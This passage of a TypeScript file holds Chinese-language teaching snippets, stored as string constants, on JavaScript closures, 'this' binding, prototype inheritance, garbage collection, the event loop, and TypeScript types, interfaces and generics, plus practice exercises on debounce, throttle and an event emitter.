// 4. 循环中的闭包（经典面试题）
// ❌ 错误写法
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log('var 闭包错误:', i), 0) // 3 3 3
}
// ✅ 修复1：let 块级作用域
for (let j = 0; j < 3; j++) {
  setTimeout(() => console.log('let 修复:', j), 0) // 0 1 2
}
// ✅ 修复2：IIFE + 闭包
for (var k = 0; k < 3; k++) {
  ;((_k: number) => setTimeout(() => console.log('IIFE 修复:', _k), 0))(k)
}

// ⚠️ 内存泄漏风险
// 闭包会阻止变量被GC回收，长时间不用的闭包应解除引用

console.log('✅ 闭包原理完成')`

const codeS8_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  this 五大绑定场景 ★ 面试必问                                 ║
 * ║  this 的值在函数调用时确定（不是定义时！）                      ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 普通函数调用 → this = window | undefined(strict) ═══
function normalFn() {
  return this // 非严格模式: window, 严格模式: undefined
}
console.log('① 普通调用 this:', normalFn() === undefined) // true（strict）

// ═══ ② 对象方法调用 → this = 调用者对象 ═══
const obj = {
  name: '小明',
  sayHi() {
    return \`Hi, I'm \${this.name}\`
  },
}
console.log("② 方法调用:", obj.sayHi()) // "Hi, I'm 小明"

// 陷阱：方法被提取出来单独调用
const fn = obj.sayHi
// console.log(fn()) // TypeError或undefined（this丢失！）

// ═══ ③ new 构造函数 → this = 新创建的实例 ═══
function Person(this: any, name: string) {
  this.name = name
  // 隐式: return this
}
const p = new (Person as any)('李四')
console.log('③ new 调用:', p.name) // "李四"

// ═══ ④ call / apply / bind — 显式绑定 this ═══
function greet(this: any, greeting: string) {
  return \`\${greeting}, \${this.name}!\`
}
const user = { name: '王五' }
console.log('④ call:', greet.call(user, '你好'))           // "你好, 王五!"
console.log('④ apply:', greet.apply(user, ['你好']))       // "你好, 王五!"
const boundGreet = greet.bind(user, '嗨')
console.log('④ bind:', boundGreet())                       // "嗨, 王五!"

// call vs apply vs bind
// call: fn.call(thisArg, arg1, arg2, ...) — 一个个传参
// apply: fn.apply(thisArg, [arg1, arg2]) — 数组传参
// bind: fn.bind(thisArg, ...args) — 返回新函数（永久绑定，不执行）

// ═══ ⑤ 箭头函数 → this = 继承外层词法 this ═══
const arrowObj = {
  name: '箭头测试',
  regularFn() {
    return this.name // this = arrowObj
  },
  arrowFn: () => {
    return this // 箭头函数 this = 外层 this（不是 arrowObj！）
  },
}
console.log('⑤ 普通方法 this.name:', arrowObj.regularFn()) // "箭头测试"
console.log('⑤ 箭头函数 this:', arrowObj.arrowFn()) // undefined（外层是模块作用域）

// ═══ ⑥ 手写 call / apply / bind 源码 ═══
// 核心原理：临时把函数挂到 context 上，执行后删除
Function.prototype.myCall = function (this: Function, context?: any, ...args: any[]) {
  // ① 处理 null/undefined → 指向 globalThis
  context = context ?? globalThis
  // ② 用 Symbol 创建唯一 key，避免覆盖 context 原有属性
  const fnSymbol = Symbol('fn')
  // ③ 将当前函数挂到 context 上（this 指向调用 myCall 的函数）
  context[fnSymbol] = this
  // ④ 通过 context 调用 → this 自然指向 context
  const result = context[fnSymbol](...args)
  // ⑤ 清理临时属性
  delete context[fnSymbol]
  return result
}

// apply 实现（与 call 唯一区别：参数用数组）
Function.prototype.myApply = function (this: Function, context?: any, args?: any[]) {
  context = context ?? globalThis
  const fnSymbol = Symbol('fn')
  context[fnSymbol] = this
  // apply 参数是数组（或 undefined），展开传参
  const result = context[fnSymbol](...(args ?? []))
  delete context[fnSymbol]
  return result
}

// bind 实现 — 返回新函数（不立即执行），支持柯里化 + new 兼容
Function.prototype.myBind = function (this: Function, context?: any, ...bindArgs: any[]) {
  const fn = this  // 保存原函数
  // 返回绑定后的新函数
  return function boundFn(this: any, ...callArgs: any[]) {
    // 关键判断：是否通过 new 调用？
    // new 调用时 this 指向实例（instanceof boundFn），此时忽略 context
    // 普通调用时 this 指向 window/undefined，使用 bind 的 context
    return fn.apply(
      this instanceof boundFn ? this : context,
      [...bindArgs, ...callArgs]  // 合并 bind 预填参数 + 调用时参数
    )
  }
}

// 验证三件套
function greet(this: any, g: string, p: string) { return \`\${g}, \${this.name}\${p}\` }
const u = { name: '测试' }
console.log('myCall:',  (greet as any).myCall(u, '你好', '!'))   // "你好, 测试!"
console.log('myApply:', (greet as any).myApply(u, ['Hi', '!!'])) // "Hi, 测试!!"
const b = greet.myBind(u, 'Hello')
console.log('myBind:',  b('??'))                                  // "Hello, 测试??"

// ═══ this 确定优先级（从高到低） ═══
// 1. new > 2. call/apply/bind > 3. 对象方法 obj.fn() > 4. 普通调用

console.log('✅ this 五大场景完成')`

const codeS8_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  原型链（Prototype Chain）★ JS 继承的底层机制                 ║
 * ║  prototype / __proto__ / constructor 三角关系                 ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 三角关系 ═══
// 构造函数.prototype = 原型对象
// 实例.__proto__ = 原型对象
// 原型对象.constructor = 构造函数

function Animal(name: string) {
  this.name = name
}
Animal.prototype.say = function () {
  return \`\${this.name} 叫了一声\`
}
const cat = new (Animal as any)('咪咪')
console.log('实例方法:', cat.say())                         // "咪咪 叫了一声"
console.log('cat.__proto__ === Animal.prototype:', cat.__proto__ === Animal.prototype) // true
console.log('Animal.prototype.constructor === Animal:', Animal.prototype.constructor === Animal) // true

// ═══ ② 原型链查找规则 ═══
// cat → cat.__proto__ (Animal.prototype) → Object.prototype → null
console.log("cat.hasOwnProperty('say'):", cat.hasOwnProperty('say')) // false
console.log("'say' in cat:", 'say' in cat)                          // true（原型上的）
console.log("'toString' in cat:", 'toString' in cat)                // true（Object.prototype 上）

// ═══ ③ 5种继承方案（由劣到优） ═══
//
// 【方案1】原型链继承 — 子.prototype = new 父()
// 缺点：所有子实例共享父类引用属性（如数组），修改一个影响全部
function Parent1(this: any) { this.colors = ['red', 'blue'] }
function Child1(this: any) {}
Child1.prototype = new (Parent1 as any)()
const c1a = new (Child1 as any)(), c1b = new (Child1 as any)()
c1a.colors.push('green')
// console.log(c1b.colors) // ['red', 'blue', 'green'] — 被影响了！
//
// 【方案2】借用构造函数继承 — 子中 父.call(this)
// 优点：属性不共享；缺点：方法都在构造函数里，无法复用（每个实例一份）
function Parent2(this: any, name: string) { this.name = name }
Parent2.prototype.sayHi = function () { return \`Hi, \${this.name}\` }
function Child2(this: any, name: string) {
  Parent2.call(this, name)  // 继承（复制）属性
}
const c2 = new (Child2 as any)('小明')
// c2.sayHi() // ❌ TypeError — 原型方法没继承！
//
// 【方案3】组合继承（= 方案1 + 方案2）— 经典方案
// 优点：属性不共享 + 方法复用；缺点：调用两次父类构造函数
function Parent3(this: any, name: string) { this.name = name }
Parent3.prototype.sayHi = function () { return \`Hi, \${this.name}\` }
function Child3(this: any, name: string) {
  Parent3.call(this, name)  // 第1次调用父构造（继承属性）
}
Child3.prototype = new (Parent3 as any)()  // 第2次调用父构造（继承方法）
Child3.prototype.constructor = Child3
//
// 【方案4】寄生组合继承 ★★★（最优经典方案，ES6 class 底层实现）
// 复用原型链方法 + 避免两次调用父构造
function Parent4(this: any, name: string) { this.name = name }
Parent4.prototype.sayHi = function () { return \`Hi, \${this.name}\` }

// 寄生组合核心：用 Object.create 复制父原型，不调用父构造
function Child4(this: any, name: string, age: number) {
  Parent4.call(this, name)  // 只调这一次父构造（继承属性）
  this.age = age
}
Child4.prototype = Object.create(Parent4.prototype)  // 复制原型（不调构造）
Child4.prototype.constructor = Child4  // 修正 constructor
Child4.prototype.sayAge = function () { return \`I'm \${this.age}\` }

const c4 = new (Child4 as any)('小红', 18)
console.log('寄生组合:', c4.sayHi(), c4.sayAge())  // "Hi, 小红" "I'm 18"
console.log('instanceof Child4:', c4 instanceof Child4)    // true
console.log('instanceof Parent4:', c4 instanceof Parent4)   // true
//
// 【方案5】ES6 class extends — 语法糖，底层 = 方案4
class Parent5 {
  constructor(public name: string) {}
  sayHi() { return \`Hi, \${this.name}\` }
}
class Child5 extends Parent5 {
  constructor(name: string, public age: number) {
    super(name)  // 必须调用 super() 才能使用 this
  }
  sayAge() { return \`I'm \${this.age}\` }
}
const c5 = new Child5('小刚', 20)
console.log('class extends:', c5.sayHi(), c5.sayAge())
console.log('typeof Child5:', typeof Child5)  // "function" — 类本质还是函数！

// ═══ 5种方案对比总结 ═══
// 方案1 原型链  — ❌ 引用共享  仅学习
// 方案2 构造   — ❌ 方法不复用 仅学习
// 方案3 组合   — ⚠️ 调两次构造 早期方案
// 方案4 寄生组合 — ✅ 最优经典  ES5 首选
// 方案5 class  — ✅ 最新推荐  TS/现代JS 首选

// 寄生组合继承通用工具函数
function inherit(Child: Function, Parent: Function) {
  Child.prototype = Object.create(Parent.prototype)
  Child.prototype.constructor = Child
}

// 寄生组合继承实现
function inherit(Child: Function, Parent: Function) {
  Child.prototype = Object.create(Parent.prototype)
  Child.prototype.constructor = Child
}

function Dog(this: any, name: string, breed: string) {
  Animal.call(this, name)  // 继承属性
  this.breed = breed
}
inherit(Dog, Animal)         // 继承方法
Dog.prototype.bark = function () {
  return \`\${this.name} 汪汪叫\`
}
const dog = new (Dog as any)('旺财', '拉布拉多')
console.log('继承测试:', dog.say())  // "旺财 叫了一声"（来自 Animal 原型）
console.log('继承测试:', dog.bark()) // "旺财 汪汪叫"（自己原型）

// ═══ ④ ES6 class 底层原理 ═══
// class 本质是「构造函数 + 原型」的语法糖
// typeof Dog === 'function' — 类是函数！
// class 内部自动严格模式
// class 不可直接调用（必须 new）
// class 方法不可枚举（与手动原型不同）

console.log('✅ 原型链原理完成')`

const codeS8_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  内存管理与GC（垃圾回收）                                    ║
 * ║  栈/堆分配 + 新生代/老生代 GC + WeakMap/WeakSet               ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① JS 内存分配 ═══
// 栈（Stack）：基本类型（number/string/bool/undefined/symbol/bigint）
//   固定大小，复制传值，自动回收
// 堆（Heap）：引用类型（object/array/function）
//   动态大小，复制引用，GC 回收

let a = 10
let b = a          // 栈：复制值到新位置
b = 20
console.log('a:', a, 'b:', b) // a=10, b=20（独立）

const obj1 = { val: 10 }
const obj2 = obj1  // 堆：复制引用（指向同一对象）
obj2.val = 20
console.log('obj1.val:', obj1.val) // 20（obj1 和 obj2 指向同一对象）

// ═══ ② V8 GC 策略 ═══
// 新生代（Young Generation）：Scavenge 算法
//   - 存活时间短的对象
//   - 空间小、快，复制存活对象
// 老生代（Old Generation）：标记-清除 & 标记-整理
//   - 存活时间长的对象
//   - 标记-清除（Mark-Sweep）：找到不可达对象并清除
//   - 标记-整理（Mark-Compact）：清除后整理碎片

// ═══ ③ GC 可达性 — 从根（Root）出发 ═══
// 根包括：全局对象、当前执行函数的局部变量、闭包引用的变量
// 从根出发能到达 → 保留；无法到达 → 回收

// ═══ ④ 常见内存泄漏场景 ═══
// 1. 全局变量意外
// function leak() { bar = 'leak' } // 未声明 = 全局变量，永不回收

// 2. 忘记清除的定时器
// const timer = setInterval(() => { /* ... */ }, 1000)
// 离开页面前必须 clearInterval(timer)

// 3. 脱离 DOM 的引用
// let btn = document.getElementById('btn')
// document.body.removeChild(btn) // DOM 移除了
// 但 btn 变量仍引用它 → 内存泄漏

// 4. 闭包引用大对象
// function outer() {
//   const bigData = new Array(1000000)
//   return function() { console.log('闭包') }
// }
// bigData 被闭包引用，不会被回收

// ═══ ⑤ WeakMap / WeakSet — 弱引用 ═══
// 常规 Map 的 key 被引用 → 对象不会 GC
// WeakMap 的 key 被弱引用 → 对象没有其他引用时会被 GC
const wm = new WeakMap<object, string>()
let obj: object | null = { id: 1 }
wm.set(obj, 'metadata')
console.log('weakMap has:', wm.has(obj)) // true
obj = null  // obj 失去引用
// 下次 GC 时，{ id: 1 } 和它的 weakMap 条目会被自动清除
// WeakMap 没有 .size .keys() .values() .clear()（因为不确定 GC 何时执行）

console.log('✅ 内存与GC原理完成')`

const codeS8_7 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Event Loop — 事件循环 ★ 面试必考逐行分析                      ║
 * ║  宏任务 vs 微任务，浏览器 vs Node.js 的区别                     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Event Loop 基本流程 ═══
// 1. 执行所有同步代码
// 2. 清空微任务队列（Promise.then、MutationObserver、queueMicrotask）
// 3. 取一个宏任务执行（setTimeout、setInterval、I/O、事件）
// 4. 回到步骤 2
// 即：一个宏任务 → 所有微任务 → 一个宏任务 → 所有微任务 → ...

// ═══ ② 经典面试题：预测输出 ═══
console.log('1')

setTimeout(() => {
  console.log('2')
  Promise.resolve().then(() => console.log('3'))
}, 0)

Promise.resolve().then(() => {
  console.log('4')
  setTimeout(() => console.log('5'), 0)
})

console.log('6')
// 输出：1 → 6 → 4 → 2 → 3 → 5
//
// 解析：
// 同步：1, 6
// 微任务队列：[then(4)]
//   执行 then(4) → 打印 4, 加入宏任务 setTimeout(5)
// 宏任务队列：[setTimeout(2), setTimeout(5)]
//   执行 setTimeout(2) → 打印 2, 加入微任务 then(3)
//   微任务队列：[then(3)] → 清空 → 打印 3
//   执行 setTimeout(5) → 打印 5

// ═══ ③ 微任务可以「无限」添加 ═══
// 如果微任务不断创建新的微任务，会阻塞宏任务
// function addMicro() {
//   Promise.resolve().then(() => {
//     console.log('微任务')
//     addMicro() // 递归微任务 → 页面卡死！
//   })
// }

// ═══ ③-1 UI 渲染 & requestAnimationFrame 执行时机 ═══
// 浏览器一帧的完整生命周期（60fps = 每帧 ~16.6ms）：
// ┌─────────────────────────────────────┐
// │ 1. 宏任务（一次一个）                 │
// │ 2. 清空微任务队列（全部）              │
// │ 3. requestAnimationFrame 回调（渲染前）│
// │ 4. 样式计算 / 布局 / 绘制（渲染）      │
// │ 5. requestIdleCallback（空闲时间）     │
// └─────────────────────────────────────┘
//
// 关键结论：
//   rAF 在渲染之前执行（每帧1次，适合做动画）
//   rAF 回调中产生的微任务，在当前帧渲染前清空
//   如果一帧内宏任务+微任务太久，rAF 会被推迟（掉帧！）
//
// 验证题：
//   requestAnimationFrame(() => console.log('rAF'))
//   Promise.resolve().then(() => console.log('微任务'))
//   setTimeout(() => console.log('宏任务'), 0)
//   console.log('同步')
//   输出：同步 → 微任务 → rAF → 宏任务（因为 rAF 在微任务之后、下个宏任务之前）

// ═══ ④ Node.js Event Loop（6个阶段） ═══
//    ┌───────────┐
//  ┌>│ timers    │ setTimeout / setInterval 回调
//  │ └───────────┘
//  │ ┌───────────┐
//  │ │ pending   │ 系统操作回调
//  │ └───────────┘
//  │ ┌───────────┐
//  │ │ idle/prepare │ 内部使用
//  │ └───────────┘
//  │ ┌───────────┐
//  │ │ poll      │ I/O 回调（大部分回调在这里）
//  │ └───────────┘
//  │ ┌───────────┐
//  │ │ check     │ setImmediate 回调
//  │ └───────────┘
//  │ ┌───────────┐
//  └─┤ close     │ close 事件回调
//    └───────────┘
// 每个阶段之间清空微任务和 process.nextTick

// ═══ ⑤ 浏览器 vs Node.js 关键区别 ═══
// 浏览器 Event Loop：标准 HTML5 规范
//   - 每个宏任务后清空微任务
//   - requestAnimationFrame 在渲染前
// Node.js Event Loop：基于 libuv
//   - process.nextTick 优先级高于微任务！
//   - setImmediate 在 check 阶段

// 真题：setTimeout(()=>{},0) vs setImmediate()
// setTimeout 在 timers 阶段，setImmediate 在 check 阶段
// 在 I/O 回调中，setImmediate 先执行
// 在主模块中，顺序不确定（受进程性能影响）

// ═══ ⑥ 经典面试题2：async/await 嵌套分析 ═══
console.log('--- 面试题2 开始 ---')
async function async1() {
  console.log('a1 start')
  await async2()
  // await 后面的代码 = Promise.then() = 微任务
  console.log('a1 end')
}
async function async2() {
  console.log('a2')
}
console.log('script start')
setTimeout(() => console.log('setTimeout'), 0)
async1()
new Promise<void>(resolve => {
  console.log('promise1')
  resolve()
}).then(() => {
  console.log('promise2')
})
console.log('script end')
/*
 * 逐行分析：
 * 1. 同步代码：script start → a1 start → a2 → promise1 → script end
 * 2. 微任务队列：
 *    - await 后面的 a1 end（来自 async2 结束后）
 *    - then 的 promise2
 * 3. 清空微任务：a1 end → promise2
 * 4. 宏任务：setTimeout
 *
 * 最终输出：script start → a1 start → a2 → promise1 → script end
 *          → a1 end → promise2 → setTimeout
 *
 * 关键：await 本质 = Promise.resolve().then(() => { /*后面代码* /})
 */

// ═══ ⑦ 终极面试题：复杂嵌套 ═══
console.log('--- 面试题3 开始 ---')
Promise.resolve().then(() => {
  console.log('then1')
  Promise.resolve().then(() => {
    console.log('then2')
    setTimeout(() => console.log('timer1'), 0)
  })
})
setTimeout(() => {
  console.log('timer2')
  Promise.resolve().then(() => console.log('then3'))
}, 0)
console.log('end')
/*
 * 逐行分析：
 * 1. 同步：end
 * 2. 微任务队列：[then1]
 * 3. 执行 then1 → 打印 then1 → 入队 [then2]
 * 4. 执行 then2 → 打印 then2 → 入队宏任务 [timer1]
 * 5. 微任务空了，执行宏任务：[timer2, timer1]
 * 6. timer2 → 打印 timer2 → then3 入队微任务
 * 7. 清空微任务：then3
 * 8. 下一个宏任务：timer1
 *
 * 输出：end → then1 → then2 → timer2 → then3 → timer1
 */

console.log('✅ Event Loop 原理完成（运行代码查看输出顺序）')`

const codeS8_practice = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 8 配套实操 — 手写核心 + 继承 + 防抖节流 + 发布订阅     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ 任务1：手写 call / apply / bind ═══
// call 实现（核心：临时挂载函数到 context 上执行）
Function.prototype.myCall = function (this: Function, context?: any, ...args: any[]) {
  context = context ?? globalThis
  const fnSymbol = Symbol('fn')       // 用 Symbol 避免属性名冲突
  context[fnSymbol] = this
  const result = context[fnSymbol](...args)
  delete context[fnSymbol]
  return result
}

// apply 实现（与 call 唯一区别：参数是数组）
Function.prototype.myApply = function (this: Function, context?: any, args?: any[]) {
  context = context ?? globalThis
  const fnSymbol = Symbol('fn')
  context[fnSymbol] = this
  const result = context[fnSymbol](...(args ?? []))
  delete context[fnSymbol]
  return result
}

// bind 实现（返回新函数，可柯里化，兼容 new 调用）
Function.prototype.myBind = function (this: Function, context?: any, ...bindArgs: any[]) {
  const fn = this
  return function (this: any, ...callArgs: any[]) {
    // new 调用时 this 指向实例，不绑定 context
    return fn.apply(
      this instanceof fn ? this : context,
      [...bindArgs, ...callArgs]
    )
  }
}

// 验证 call
function greet(this: any, greeting: string, punctuation: string) {
  return \`\${greeting}, \${this.name}\${punctuation}\`
}
const person = { name: '张三' }
console.log('myCall:', (greet as any).myCall(person, '你好', '!'))   // "你好, 张三!"
console.log('myApply:', (greet as any).myApply(person, ['Hi', '!!'])) // "Hi, 张 三!!"
const boundGreet = greet.myBind(person, 'Hello')
console.log('myBind:', boundGreet('??'))                              // "Hello, 张三??"

// ═══ 任务2：寄生组合继承（最优方案，class extends 底层） ═══
// 父类
function Animal(this: any, name: string) {
  this.name = name
}
Animal.prototype.eat = function () {
  return \`\${this.name} 在吃东西\`
}

// 寄生组合继承核心函数
function inherit(Child: Function, Parent: Function) {
  // 创建父类原型的副本
  Child.prototype = Object.create(Parent.prototype)
  // 修复 constructor 指向
  Child.prototype.constructor = Child
}

// 子类
function Dog(this: any, name: string, breed: string) {
  // 1. 调用父类构造函数（继承属性）
  Animal.call(this, name)
  this.breed = breed
}
// 2. 继承父类原型方法
inherit(Dog, Animal)
// 3. 添加子类自己的方法
Dog.prototype.bark = function () {
  return \`\${this.name}（\${this.breed}）汪汪叫!\`
}

const dog = new (Dog as any)('小黑', '柴犬')
console.log(dog.eat())    // "小黑 在吃东西"（继承自 Animal）
console.log(dog.bark())   // "小黑（柴犬）汪汪叫!"（Dog 自有）
console.log('dog instanceof Dog:', dog instanceof Dog)         // true
console.log('dog instanceof Animal:', dog instanceof Animal)   // true

// ═══ 任务3：防抖 & 节流（TS 泛型版） ═══
// 防抖：n 秒内重复触发只执行最后一次（搜索框）
function debounce<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let timer: ReturnType<typeof setTimeout> | null = null
  return function (this: any, ...args: Parameters<T>) {
    if (timer !== null) clearTimeout(timer)
    timer = setTimeout(() => {
      fn.apply(this, args)
      timer = null
    }, delay)
  }
}

// 节流：每 n 秒最多执行一次（滚动/resize）
function throttle<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let lastTime = 0
  return function (this: any, ...args: Parameters<T>) {
    const now = Date.now()
    if (now - lastTime >= delay) {
      fn.apply(this, args)
      lastTime = now
    }
  }
}

// 测试防抖
let count = 0
const debouncedFn = debounce(() => console.log(\`防抖触发 #\${++count}\`), 200)
debouncedFn(); debouncedFn(); debouncedFn() // 只输出1次

// 测试节流
let tCount = 0
const throttledFn = throttle(() => console.log(\`节流触发 #\${++tCount}\`), 100)
throttledFn(); throttledFn(); throttledFn() // 至少间隔100ms

// ═══ 任务4：发布订阅模式（EventEmitter） ═══
class EventEmitter {
  private events = new Map<string, Set<Function>>()

  // 订阅事件
  on(event: string, listener: Function): this {
    if (!this.events.has(event)) {
      this.events.set(event, new Set())
    }
    this.events.get(event)!.add(listener)
    return this
  }

  // 取消订阅
  off(event: string, listener: Function): this {
    this.events.get(event)?.delete(listener)
    return this
  }

  // 触发事件（广播给所有订阅者）
  emit(event: string, ...args: any[]): boolean {
    const listeners = this.events.get(event)
    if (!listeners || listeners.size === 0) return false
    listeners.forEach(fn => { try { fn(...args) } catch (e) { console.error(e) } })
    return true
  }

  // 只触发一次
  once(event: string, listener: Function): this {
    const wrapper = (...args: any[]) => {
      listener(...args)
      this.off(event, wrapper)
    }
    this.on(event, wrapper)
    return this
  }

  // 移除所有监听
  removeAll(event?: string): this {
    if (event) this.events.delete(event)
    else this.events.clear()
    return this
  }
}

// 测试发布订阅
const bus = new EventEmitter()

// 订阅者1
bus.on('user:login', (user: string) =>
  console.log(\`📢 通知1: \${user} 登录了\`)
)
// 订阅者2
bus.on('user:login', (user: string) =>
  console.log(\`📢 通知2: 记录 \${user} 登录日志\`)
)
// 一次性监听
bus.once('user:logout', (user: string) =>
  console.log(\`📢 \${user} 退出了（只执行一次）\`)
)

// 触发事件
console.log('--- 第一次 login 广播 ---')
bus.emit('user:login', '李四')
console.log('--- 第二次 login 广播 ---')
bus.emit('user:login', '王五')

// 验证 once
console.log('--- logout 广播 ---')
bus.emit('user:logout', '李四')  // 执行
bus.emit('user:logout', '王五')  // 不执行（已移除）

console.log('✅ 阶段8实操：call/apply/bind + 寄生组合继承 + 防抖节流 + 发布订阅完成')`

// ==================== 阶段 9：TypeScript 7 衔接 代码常量 ====================

const codeS9_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  TS 基础类型体系 — JS 弱类型痛点的终极解药                    ║
 * ║  原类型 / 联合类型 / 交叉类型 / 字面量类型 / 类型推断          ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// 对比 JS 的坑 → TS 怎么解决的
// ==========================================

// ── ① 基础类型注解（解决 JS "typeof null === 'object'" 之类的坑） ──
const userName: string = '张三'         // 字符串
const age: number = 28                  // 数字（整数/浮点统称 number）
const isActive: boolean = true          // 布尔
const nothing: null = null              // 只有 null
const notSet: undefined = undefined     // 只有 undefined
const uniqueId: symbol = Symbol('id')   // 唯一符号
const bigNumber: bigint = 123n          // 大整数（ES2020）
// ❌ age = '28'  // TS 编译报错：Type 'string' is not assignable to type 'number'

// ── ② any / unknown（JS→TS 迁移必经之路） ──
let loose: any = 42     // any：关闭类型检查（逃生舱，少用！）
loose = 'hello'
loose.foo()             // 不报错，但运行时可能炸 💥

let safe: unknown = 42  // unknown：安全的 any（必须类型断言后使用）
safe = 'hello'
// safe.toUpperCase()   // ❌ 报错：Object is of type 'unknown'
if (typeof safe === 'string') {
  safe.toUpperCase()    // ✅ 类型收窄后安全使用
}

// ── ③ 数组 & 元组 ──
const list: number[] = [1, 2, 3]           // 数组
const matrix: number[][] = [[1, 2], [3, 4]] // 二维
const tuple: [string, number] = ['name', 1] // 元组（定长定类型）
// tuple[1] = 'str'  // ❌ 元组指定位置有类型约束

// ════════════════════════════════════
// TS 对 JS 的超级增强：联合 / 交叉 / 字面量
// ════════════════════════════════════

// ── ④ 联合类型（Union）— 变量可以是多种类型之一 ──
type Status = 'pending' | 'fulfilled' | 'rejected' // ← 字面量联合！
let orderStatus: Status = 'pending'   // ✅
// orderStatus = 'deleted'  // ❌ 不是联合成员

// 联合 + 类型收窄（Narrowing）
function printId(id: number | string) {
  // id.toUpperCase()  // ❌ number 上没有这个方法
  if (typeof id === 'string') {
    console.log('字符串ID大写:', id.toUpperCase()) // ✅ 收窄后安全
  } else {
    console.log('数字ID两位:', id.toFixed(2))      // ✅
  }
}
printId(101)
printId('abc-123')

// ── ⑤ 交叉类型（Intersection）— 合并多个类型 ──
interface Named { name: string }
interface Aged { age: number }
type Person = Named & Aged  // 同时拥有 name 和 age
const person: Person = { name: '李四', age: 30 } // ✅ 两个属性都必须有

// ── ⑥ 字面量类型（Literal）— 值本身就是类型 ──
let direction: 'left' | 'right' | 'up' | 'down' = 'left'
// direction = 'forward'  // ❌
const PI: 3.14 = 3.14       // 数字字面量
const IS_TRUE: true = true  // 布尔字面量

// ── ⑦ 类型推断 — TS 会自动推断，不用每次都写 ──
let inferredStr = 'hello'   // TS 推断为 string
// inferredStr = 42         // ❌ 自动推断后也有类型约束
const inferredObj = { name: '王五', age: 25 }
// 推断类型：{ name: string; age: number }

// ── ⑧ 类型断言 — 告诉 TS "我比你更懂这个类型" ──
const el = document.getElementById('app') as HTMLDivElement  // 方式1
const el2 = <HTMLDivElement>document.getElementById('app')  // 方式2（JSX 中冲突）
// 非空断言 !：告诉 TS 这里一定不是 null/undefined
// const user = getUser()!  // 返回 User 而不是 User | null

console.log('✅ TS 基础类型体系完成')`

const codeS9_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  interface / type — 对象/数组/函数的类型约束                  ║
 * ║  JS 对象只有运行时千奇百怪 → TS 在编译时就锁死结构             ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① interface：描述对象形状（可扩展） ═══
interface User {
  readonly id: number          // 只读，不可修改
  name: string
  age: number
  email?: string               // 可选属性
  role: 'admin' | 'user'       // 联合字面量
  createdAt: Date
  greet(): string              // 方法签名
}
const user: User = {
  id: 1,
  name: '小明',
  age: 28,
  role: 'admin',
  createdAt: new Date(),
  greet() { return \`你好，我是\${this.name}\` },
}
// user.id = 2  // ❌ readonly

// interface 可扩展（声明合并）
interface User {
  avatar?: string  // 自动合并到上面，不冲突
}

// ── interface 继承 ──
interface AdminUser extends User {
  permissions: string[]
  manageUsers(): void
}

// ═══ ② type：类型别名（更灵活，支持联合/交叉等） ═══
type Point = { x: number; y: number }
type ID = string | number          // type 可以做联合，interface 不行
type Response<T> = {               // type 可以做泛型（interface 也可以）
  code: number
  data: T
  message: string
}

// ── interface vs type 关键区别 ──
// interface: 可继承、可声明合并、更适合描述对象
// type: 更灵活、支持联合/交叉/映射/tuple、适合复杂类型运算

// ═══ ③ 数组类型约束 ═══
const numbers: number[] = [1, 2, 3]          // 简写
const strings: Array<string> = ['a', 'b']     // 泛型写法
const mixed: (string | number)[] = [1, 'a', 2]
const readonlyArr: readonly number[] = [1, 2, 3]   // 只读数组
// readonlyArr[0] = 99  // ❌
// readonlyArr.push(4)  // ❌

// ═══ ④ 函数类型约束 ═══
// 完整签名
function add(a: number, b: number): number {
  return a + b
}

// 箭头函数类型签名
type MathFn = (a: number, b: number) => number
const multiply: MathFn = (a, b) => a * b
const divide: MathFn = function (a, b) { return a / b }

// 函数重载（同一个函数多种调用方式）
function format(value: number): string
function format(value: string): string
function format(value: number | string): string {
  if (typeof value === 'number') return value.toFixed(2)
  return value.trim()
}
console.log('format(3.14159):', format(3.14159))    // "3.14"
console.log("format(' hello '):", format(' hello ')) // "hello"

// 可选参数 & 默认参数 & rest
function greet(name: string, greeting: string = '你好', ...tags: string[]): string {
  return \`\${greeting}, \${name}! 标签: \${tags.join(', ')}\`
}
console.log(greet('小明'))                        // "你好, 小明! 标签: "
console.log(greet('李雷', 'Hi', 'VIP', '学生'))  // "Hi, 李雷! 标签: VIP, 学生"

// void — 无返回值
function log(msg: string): void { console.log(msg) }
// never — 永不返回（抛异常/死循环）
function throwError(msg: string): never { throw new Error(msg) }

console.log('✅ interface / type / 函数类型约束完成')`

const codeS9_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  泛型（Generics）— TS 中最强大的抽象能力                      ║
 * ║  从基础泛型 → 泛型约束 → 泛型工具类型                       ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 泛型函数 — 类型参数化 ═══
// 不用泛型：any 丢失类型信息
function identityAny(arg: any): any { return arg }
const r1: string = identityAny('hello') // 丢失了类型！TS 以为 r1 是 any

// ✅ 用泛型：保留类型信息
function identity<T>(arg: T): T { return arg }
const r2 = identity('hello')            // r2: string（自动推断）
const r3 = identity<number>(42)         // r3: number（显式指定）
const r4 = identity<{ name: string }>({ name: '张三' }) // r4.name ✅

// ── 实际场景：通用请求函数 ──
async function fetchData<T>(url: string): Promise<T> {
  const res = await fetch(url)
  if (!res.ok) throw new Error(\`HTTP \${res.status}\`)
  return res.json() as Promise<T>
}
// const user = await fetchData<User>('/api/user/1')   // 类型安全！

// ═══ ② 泛型接口 & 泛型类 ═══
interface ApiResponse<T> {
  code: number
  data: T
  message: string
  timestamp: number
}
type UserResponse = ApiResponse<{ id: number; name: string }>
type ListResponse = ApiResponse<{ items: string[]; total: number }>

// 泛型类
class Stack<T> {
  private items: T[] = []
  push(item: T) { this.items.push(item) }
